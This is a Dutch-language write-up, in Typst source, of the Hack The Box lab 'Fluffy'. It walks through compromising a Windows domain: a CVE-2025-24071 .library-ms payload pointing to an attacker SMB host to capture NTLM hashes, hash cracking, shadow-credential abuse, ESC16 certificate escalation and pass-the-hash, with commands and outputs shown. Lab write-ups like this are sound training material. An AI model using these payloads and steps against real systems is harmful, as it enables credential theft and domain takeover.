#import "/template.typ": article

#document(
  "/writeups/fluffy.html",
  title: "Fluffy",
  date: datetime(year: 2026, month: 10, day: 22),
  keywords: ("windows", "easy"),
)[
  #show: article

  Intro tekst van HTB:

  #quote[
    As is common in real life Windows pentests, you will start the Fluffy box
    with credentials for the following account: j.fleischman / J0elTHEM4n1990!
  ]

  Credentials worden dus al aangeleverd en dit is dus een pentest waar ik al een
  foothold in de omgeving heb. Zo te zien heb ik met deze credentials geen
  `winrm` of `rdp` mogelijkheid.

  = Nmap

  Hiermee valt vooral poort `5985` op waar een webserver op draait. Daarnaast
  vooral de standaard poorten voor LDAP/Kerberos maar niks wat er direct
  uitspringt. Wel is te zien dat de domein naam `fluffy.htb` is.

  = Shares

  Omdat ik niet echt een ingang voor command execution heb ben ik gaan kijken
  naar data die ik wel heb, mogelijke toegang tot shares en user enumeratie via
  LDAP of SMB. Qua shares zie ik een `IT` share met lees/schrijf rechten wat een
  goede eerste kandidaat is.

  In deze share staat een _Upgrade_Notice.pdf_ welke beschrijft dat er geüpdatet
  moet worden in verband met de volgende CVE's:

  - CVE-2025-24996 (critical)
  - CVE-2025-24071 (critical)
  - CVE-2025-46785 (high)
  - CVE-2025-29968 (high)
  - CVE-2025-21193 (medium)
  - CVE-2025-3445 (low)

  Verder zijn er ook twee executables/programma's, eentje is KeePass maar ik kom
  geen `.kdbx` bestand tegen, een andere is `Everything.exe` wat lijkt op iets
  dat gebruikt kan worden voor het zoeken naar bestanden. Reverse engineering is
  vrij fanatiek als er al een aantal CVE's zijn waar deze server mogelijk
  vatbaar voor is.

  Een paar van de CVE's hebben te maken met zipfiles. Een aantal zijn alleen
  relevant als ik al toegang heb, wat nog niet het geval is.

  = CVE-2025-24071

  Deze CVE geeft aan dat zipfiles die uitgepakt worden een SMB verzoek kunnen
  doen. Nu zie ik in de share twee `zipfiles` staan die uitgepakt zijn. Dit kan
  dus geen kwaad om te valideren, ik heb immers schrijf rechten op de share dus
  als deze uitgepakt wordt dan weten ik genoeg.

  #quote[
    HTB note, de zipfile wordt wel opgeruimd dus er draait iets van een cleanup
    script hier. Dit is anders dan een uitgepakt bestand zien maar een aanname
    dat dit onderdeel is van deze box kan gedaan worden.
  ]

  Er is hier een bestaande #link(
    "https://github.com/ThemeHackers/CVE-2025-24071",
  )[PoC] voor maar de exploit ziet er simpel uit. Niet meer dan een
  `.library-ms` bestand in de zipfile. Voordat ik de PoC probeer eerst maar een
  handmatige test, gelijk een goede oefening.

  Met een relatief simpele `pwn.library-ms` bestand in een zipfile met de
  volgende inhoud krijg ik een request terug:

  ```xml
  <?xml version="1.0" encoding="UTF-8"?>
  <libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
    <searchConnectorDescriptionList>
      <searchConnectorDescription>
        <simpleLocation>
          <url>\\10.10.14.54\shared</url>
        </simpleLocation>
      </searchConnectorDescription>
    </searchConnectorDescriptionList>
  </libraryDescription>
  ```

  Op de attacker:

  ```bash
  sudo responder -w -v -I tun0

  ...

  [SMB] NTLMv2-SSP Client   : 10.129.232.88
  [SMB] NTLMv2-SSP Username : FLUFFY\p.agila
  [SMB] NTLMv2-SSP Hash     : p.agila::FLUFFY:cf43...:D848...
  ```

  = p.agila

  Responder kreeg de hash van de `p.agila` gebruiker terug en met hashcat kan ik
  deze proberen te kraken. Dit gedaan via het volgende command:

  ```bash
  hashcat ntlm /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt

  Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
  The following mode was auto-detected as the only one matching your input hash:

  5600 | NetNTLMv2 | Network Protocol

  <SNIP>

  P.AGILA:...:prometheusx-303

  Session..........: hashcat
  Status...........: Cracked
  Hash.Mode........: 5600 (NetNTLMv2)
  Hash.Target......: P.AGILA::FLUFFY:5a529cbbf6f6739d:9fc14ef75bb1d08f0a...000000
  Guess.Base.......: File (/opt/SecLists/Passwords/Leaked-Databases/rockyou.txt)
  Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
  ```

  Hiermee zijn de volgende credentials verkregen: `p.agila:prometheusx-303` Een
  snelle check en hiermee heb ik:

  - SMB
  - LDAP
  - *Geen* winrm :(

  == Bloodhound

  Om beter inzicht te krijgen in de omgeving en wat nou daadwerkelijk mogelijk
  is bloodhound gedraaid via:

  ```bash
  nxc ldap DC01.fluffy.htb \
    -u 'p.agila' -p 'prometheusx-303' \
    --dns-server 10.129.232.88 \
    --bloodhound --collection all
  ```

  Hier is te zien dat `p.agila` onderdeel is van de _service account managers_
  groep die `generic all` rechten op de service accounts heeft. Er is een
  `winrm_svc` dus dit is een mogelijke ingang.

  Via `bloodyad` kan ik hiermee de NT-hash van `winrm_svc` achterhalen.

  ```bash
  bloodyad --host DC01.fluffy.htb \
    -u 'p.agila' -p 'prometheusx-303' \
    add groupMember 'Service Accounts' 'p.agila'
  # p.agila added to Service Accounts

  bloodyad --host 10.129.232.88 \
    -u 'p.agila' -p 'prometheusx-303' \
    -d fluffy.htb add shadowCredentials winrm_svc
  # [+] KeyCredential generated with following sha256 of RSA key: 06f07682cce710ad78abc49b94fc0504c29bd90913d71b18e3dbe3f47a9a0276
  # [+] TGT stored in ccache file winrm_svc_Ny.ccache
  #
  # NT: 33bd09dcd697600edf6b3a7af4875767
  ```

  == Alternatieven

  Certipy kan ook gebruikt worden voor het verkrijgen van de hash:

  ```bash
  certipy-ad shadow auto \
    -u 'p.agila' -p 'prometheusx-303' \
    -account winrm_svc -dc-ip 10.129.232.88
  # Certipy v5.1.0 - by Oliver Lyak (ly4k)
  #
  # [*] Targeting user 'winrm_svc'
  # [*] Generating certificate
  # [*] Certificate generated
  # [*] Generating Key Credential
  # [*] Key Credential generated with DeviceID 'd39c7534b57340cca2531c68739332ae'
  # [*] Adding Key Credential with device ID 'd39c7534b57340cca2531c68739332ae' to the Key Credentials for 'winrm_svc'
  # [*] Successfully added Key Credential with device ID 'd39c7534b57340cca2531c68739332ae' to the Key Credentials for 'winrm_svc'
  # [*] Authenticating as 'winrm_svc' with the certificate
  # [*] Certificate identities:
  # [*]     No identities found in this certificate
  # [*] Using principal: 'winrm_svc@fluffy.htb'
  # [*] Trying to get TGT...
  # [*] Got TGT
  # [*] Saving credential cache to 'winrm_svc.ccache'
  # [*] Wrote credential cache to 'winrm_svc.ccache'
  # [*] Trying to retrieve NT hash for 'winrm_svc'
  # [*] Restoring the old Key Credentials for 'winrm_svc'
  # [*] Successfully restored the old Key Credentials for 'winrm_svc'
  # [*] NT hash for 'winrm_svc': 33bd09dcd697600edf6b3a7af4875767
  ```

  Netexec werkt ook voor het toevoegen van de gebruiker aan een groep:

  ```bash
  nxc ldap 10.129.232.88 -u 'p.agila' -p 'prometheusx-303' \
    -M modify-group -o USER=p.agila GROUP="Service Accounts"
  ```

  = winrm_svc

  De hash van `winrm_svc` was verkregen en hiermee is het ook mogelijk om een
  shell via winrm te krijgen op de box. Hiermee ook gelijk de user flag te
  pakken.

  ```bash
  evil-winrm-py -i DC01.fluffy.htb \
    -u 'winrm_svc' -H '33bd09dcd697600edf6b3a7af4875767'
  ```

  = PrivEsc

  Naast `winrm_svc` is op dezelfde manier ook de NT-hash van `ca_svc` te
  achterhalen. Dit service account heeft rechten op certificaten. Hier zijn
  meerdere misconfiguraties mogelijk. Dit is met `certipy-ad` te scannen.

  ```
  certipy-ad find -dc-ip 10.129.232.88 \
    -u 'ca_svc' -hashes 'ca0f4f9e9eb8a092addf53bb03fc98c8' \
    -vulnerable -stdout

  <SNIP>

  Certificate Authorities
    0
      CA Name                             : fluffy-DC01-CA
      DNS Name                            : DC01.fluffy.htb
      Certificate Subject                 : CN=fluffy-DC01-CA, DC=fluffy, DC=htb

      <SNIP>

      [!] Vulnerabilities
        ESC16                             : Security Extension is disabled.
      [*] Remarks
        ESC16                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
  Certificate Templates                   : [!] Could not find any certificate templates
  ```

  Hier is te zien dat `Security Extension` uit staat, wat een privesc
  mogelijkheid bied en hiervoor kan ik het stappenplan op #link(
    "https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally",
  )[certipy wiki] volgen.

  Als overzicht de gedraaide commands:

  ```bash
  # Zet UPN naar administrator
  certipy-ad account -u 'ca_svc' -hashes 'ca0f4f9e9eb8a092addf53bb03fc98c8' \
      -dc-ip 10.129.232.88 -user 'ca_svc' -upn 'adminstrator' update

  # Vraag het certificaat op
  certipy-ad req -u 'ca_svc' -hashes 'ca0f4f9e9eb8a092addf53bb03fc98c8' \
      -dc-ip 10.129.232.88 -target 'DC01.FLUFFY.HTB' -ca 'fluffy-DC01-CA' \
      -template 'User' -sid 'S-1-5-21-497550768-2797716248-2627064577-500'

  # Zet UPN terug, is nodig om issues te voorkomen met dubbele namen
  certipy-ad account -u 'ca_svc' -hashes 'ca0f4f9e9eb8a092addf53bb03fc98c8' \
      -dc-ip 10.129.232.88 -user 'ca_svc' -upn 'ca_svc@fluffy.htb' update

  # Autoriseer met het eerder gedownloade certificaat
  certipy-ad auth -dc-ip 10.129.232.88 -pfx administrator.pfx -domain 'FLUFFY.HTB'
  # [*] Got hash for 'administrator@fluffy.htb': aad3b435b51404eeaad3b435b51404ee:8da83a3fa618b6e3a00e93f676c92a6e
  ```

  De hash die hiermee verkregen is kan met een _pass the hash_ gebruikt worden
  om in te loggen op de server.

  ```bash
  evil-winrm-py -i fluffy.htb -u administrator -H '8da83a3fa618b6e3a00e93f676c92a6e'
  ```

  En hiermee volledige admin rechten en de root flag te pakken.
]
